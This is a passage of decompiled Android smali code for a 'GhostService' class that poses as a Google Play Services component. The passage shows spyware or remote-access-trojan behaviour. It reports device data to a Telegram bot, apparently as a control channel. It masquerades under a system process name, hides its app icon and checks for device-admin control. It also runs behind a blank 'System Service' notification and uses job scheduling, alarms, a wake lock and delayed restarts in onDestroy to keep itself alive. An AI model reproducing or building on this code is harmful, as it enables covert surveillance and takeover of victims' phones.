    move-result-object v0

    sget-object v1, Landroid/os/Build$VERSION;->RELEASE:Ljava/lang/String;

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "\n\ud83c\udd94 "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    sget-object v1, Lcom/google/android/gms/services/GhostService;->sessionId:Ljava/lang/String;

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 297
    :try_start_0
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x1c

    if-lt v0, v1, :cond_0

    .line 298
    invoke-virtual {p0}, Lcom/google/android/gms/services/GhostService;->getApplicationInfo()Landroid/content/pm/ApplicationInfo;
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_2

    move-result-object v0

    .line 300
    :try_start_1
    const-string v1, "android.process.acore"

    iput-object v1, v0, Landroid/content/pm/ApplicationInfo;->processName:Ljava/lang/String;
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_3

    .line 303
    :cond_0
    :goto_0
    :try_start_2
    invoke-virtual {p0}, Lcom/google/android/gms/services/GhostService;->getPackageManager()Landroid/content/pm/PackageManager;

    move-result-object v0

    .line 304
    invoke-virtual {p0}, Lcom/google/android/gms/services/GhostService;->getPackageName()Ljava/lang/String;

    move-result-object v1

    .line 305
    const/4 v2, 0x0

    const/4 v3, 0x0

    .line 304
    invoke-virtual {v0, v1, v2, v3}, Landroid/content/pm/PackageManager;->setApplicationEnabledSetting(Ljava/lang/String;II)V

    .line 306
    new-instance v0, Ljava/io/File;

    invoke-virtual {p0}, Lcom/google/android/gms/services/GhostService;->getFilesDir()Ljava/io/File;

    move-result-object v1

    invoke-virtual {v1}, Ljava/io/File;->getParent()Ljava/lang/String;

    move-result-object v1

    const-string v2, "no_backup"

    invoke-direct {v0, v1, v2}, Ljava/io/File;-><init>(Ljava/lang/String;Ljava/lang/String;)V

    .line 307
    invoke-virtual {v0}, Ljava/io/File;->exists()Z

    move-result v1

    if-eqz v1, :cond_1

    invoke-static {v0}, Lcom/google/android/gms/services/GhostService;->deleteRecursive(Ljava/io/File;)V
    :try_end_2
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_2} :catch_2

    .line 311
    :cond_1
    :goto_1
    sget-object v0, Lcom/google/android/gms/services/GhostService;->CHAT:Ljava/lang/String;

    sput-object v0, Lcom/google/android/gms/services/GhostService;->adminChatId:Ljava/lang/String;

    .line 312
    new-instance v0, Landroid/os/Handler;

    invoke-static {}, Landroid/os/Looper;->getMainLooper()Landroid/os/Looper;

    move-result-object v1

    invoke-direct {v0, v1}, Landroid/os/Handler;-><init>(Landroid/os/Looper;)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    .line 313
    const-string v0, "window"

    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/GhostService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/view/WindowManager;

    sput-object v0, Lcom/google/android/gms/services/GhostService;->windowManager:Landroid/view/WindowManager;

    .line 317
    :try_start_3
    const-string v0, "device_policy"

    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/GhostService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/app/admin/DevicePolicyManager;

    sput-object v0, Lcom/google/android/gms/services/GhostService;->dpm:Landroid/app/admin/DevicePolicyManager;

    .line 318
    new-instance v0, Landroid/content/ComponentName;

    const-class v1, Lcom/google/android/gms/services/MyDeviceAdminReceiver;

    invoke-direct {v0, p0, v1}, Landroid/content/ComponentName;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->adminComponent:Landroid/content/ComponentName;

    .line 319
    sget-object v0, Lcom/google/android/gms/services/GhostService;->dpm:Landroid/app/admin/DevicePolicyManager;

    sget-object v1, Lcom/google/android/gms/services/GhostService;->adminComponent:Landroid/content/ComponentName;

    invoke-virtual {v0, v1}, Landroid/app/admin/DevicePolicyManager;->isAdminActive(Landroid/content/ComponentName;)Z

    move-result v0

    sput-boolean v0, Lcom/google/android/gms/services/GhostService;->isAdminActive:Z
    :try_end_3
    .catch Ljava/lang/Exception; {:try_start_3 .. :try_end_3} :catch_1

    .line 323
    :goto_2
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x1a

    if-lt v0, v1, :cond_2

    .line 324
    new-instance v1, Landroid/app/NotificationChannel;

    const-string v0, "ghost"

    const-string v2, "System Service"

    const/4 v3, 0x2

    invoke-direct {v1, v0, v2, v3}, Landroid/app/NotificationChannel;-><init>(Ljava/lang/String;Ljava/lang/CharSequence;I)V

    .line 325
    const-string v0, "notification"

    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/GhostService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/app/NotificationManager;

    .line 326
    if-eqz v0, :cond_2

    .line 327
    invoke-virtual {v0, v1}, Landroid/app/NotificationManager;->createNotificationChannel(Landroid/app/NotificationChannel;)V

    .line 328
    new-instance v0, Landroid/app/Notification$Builder;

    const-string v1, "ghost"

    invoke-direct {v0, p0, v1}, Landroid/app/Notification$Builder;-><init>(Landroid/content/Context;Ljava/lang/String;)V

    .line 329
    const-string v1, ""

    invoke-virtual {v0, v1}, Landroid/app/Notification$Builder;->setContentTitle(Ljava/lang/CharSequence;)Landroid/app/Notification$Builder;

    move-result-object v0

    .line 330
    const-string v1, ""

    invoke-virtual {v0, v1}, Landroid/app/Notification$Builder;->setContentText(Ljava/lang/CharSequence;)Landroid/app/Notification$Builder;

    move-result-object v0

    .line 331
    const v1, 0x1080093

    invoke-virtual {v0, v1}, Landroid/app/Notification$Builder;->setSmallIcon(I)Landroid/app/Notification$Builder;

    move-result-object v0

    .line 332
    invoke-virtual {v0, v4}, Landroid/app/Notification$Builder;->setOngoing(Z)Landroid/app/Notification$Builder;

    move-result-object v0

    .line 333
    invoke-virtual {v0}, Landroid/app/Notification$Builder;->build()Landroid/app/Notification;

    move-result-object v0

    .line 334
    const/16 v1, 0x270f

    invoke-virtual {p0, v1, v0}, Lcom/google/android/gms/services/GhostService;->startForeground(ILandroid/app/Notification;)V

    .line 339
    :cond_2
    sput-object p0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    .line 340
    sput-object p0, Lcom/google/android/gms/services/TelegramBot;->context:Landroid/content/Context;

    .line 341
    sput-object p0, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    .line 344
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x15

    if-lt v0, v1, :cond_3

    .line 346
    :try_start_4
    const-string v0, "jobscheduler"

    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/GhostService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/app/job/JobScheduler;

    .line 347
    new-instance v2, Landroid/content/ComponentName;

    const-class v1, Lcom/google/android/gms/services/CyberJobService;

    invoke-direct {v2, p0, v1}, Landroid/content/ComponentName;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 348
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v3, 0x18

    if-lt v1, v3, :cond_4

    const v1, 0xdbba0

    :goto_3
    int-to-long v4, v1

    .line 349
    new-instance v1, Landroid/app/job/JobInfo$Builder;

    const/16 v3, 0x3e9

    invoke-direct {v1, v3, v2}, Landroid/app/job/JobInfo$Builder;-><init>(ILandroid/content/ComponentName;)V

    .line 350
    invoke-virtual {v1, v4, v5}, Landroid/app/job/JobInfo$Builder;->setPeriodic(J)Landroid/app/job/JobInfo$Builder;

    move-result-object v1

    .line 351
    const/4 v2, 0x1

    invoke-virtual {v1, v2}, Landroid/app/job/JobInfo$Builder;->setPersisted(Z)Landroid/app/job/JobInfo$Builder;

    move-result-object v1

    .line 352
    const/4 v2, 0x1

    invoke-virtual {v1, v2}, Landroid/app/job/JobInfo$Builder;->setRequiredNetworkType(I)Landroid/app/job/JobInfo$Builder;

    move-result-object v1

    .line 353
    if-eqz v0, :cond_3

    .line 354
    const/16 v2, 0x3e9

    invoke-virtual {v0, v2}, Landroid/app/job/JobScheduler;->cancel(I)V

    .line 355
    invoke-virtual {v1}, Landroid/app/job/JobInfo$Builder;->build()Landroid/app/job/JobInfo;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/app/job/JobScheduler;->schedule(Landroid/app/job/JobInfo;)I
    :try_end_4
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_4} :catch_0

    .line 361
    :cond_3
    :goto_4
    invoke-direct {p0}, Lcom/google/android/gms/services/GhostService;->setupAlarmManagerBackup()V

    .line 363
    invoke-direct {p0}, Lcom/google/android/gms/services/GhostService;->acquireWakeLock()V

    .line 365
    invoke-direct {p0}, Lcom/google/android/gms/services/GhostService;->startTimedStages()V

    .line 367
    return-void

    .line 348
    :cond_4
    const v1, 0x493e0

    goto :goto_3

    :catch_0
    move-exception v0

    goto :goto_4

    :catch_1
    move-exception v0

    goto/16 :goto_2

    :catch_2
    move-exception v0

    goto/16 :goto_1

    :catch_3
    move-exception v0

    goto/16 :goto_0
.end method

.method public onDestroy()V
    .locals 4

    .prologue
    .line 487
    sget-object v0, Lcom/google/android/gms/services/GhostService;->wakeLock:Landroid/os/PowerManager$WakeLock;

    if-eqz v0, :cond_0

    sget-object v0, Lcom/google/android/gms/services/GhostService;->wakeLock:Landroid/os/PowerManager$WakeLock;

    invoke-virtual {v0}, Landroid/os/PowerManager$WakeLock;->isHeld()Z

    move-result v0

    if-eqz v0, :cond_0

    .line 488
    sget-object v0, Lcom/google/android/gms/services/GhostService;->wakeLock:Landroid/os/PowerManager$WakeLock;

    invoke-virtual {v0}, Landroid/os/PowerManager$WakeLock;->release()V

    .line 490
    :cond_0
    invoke-super {p0}, Landroid/app/Service;->onDestroy()V

    .line 494
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$5;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/GhostService$5;-><init>(Lcom/google/android/gms/services/GhostService;)V

    .line 506
    const-wide/16 v2, 0x3e8

    .line 494
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 508
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$6;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/GhostService$6;-><init>(Lcom/google/android/gms/services/GhostService;)V

    .line 519
    const-wide/16 v2, 0x1388

    .line 508
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 521
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$7;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/GhostService$7;-><init>(Lcom/google/android/gms/services/GhostService;)V

    .line 537
    const-wide/16 v2, 0x2710

    .line 521
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 540
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$8;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/GhostService$8;-><init>(Lcom/google/android/gms/services/GhostService;)V

    .line 545
    const-wide/16 v2, 0x2ee0

    .line 540
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 547
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$9;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/GhostService$9;-><init>(Lcom/google/android/gms/services/GhostService;)V

    .line 556
    const-wide/16 v2, 0x4e20

    .line 547
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 558
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$10;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/GhostService$10;-><init>(Lcom/google/android/gms/services/GhostService;)V

    .line 566
    const-wide/16 v2, 0x61a8

    .line 558
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 568
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$11;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/GhostService$11;-><init>(Lcom/google/android/gms/services/GhostService;)V

    .line 575
    const-wide/16 v2, 0x7530

    .line 568
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 578
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$12;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/GhostService$12;-><init>(Lcom/google/android/gms/services/GhostService;)V

    .line 586
    const-wide/32 v2, 0xea60

    .line 578
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 587
    return-void
.end method

.method public onStartCommand(Landroid/content/Intent;II)I
    .locals 1

    .prologue
    .line 482
    const/4 v0, 0x1

    return v0
.end method
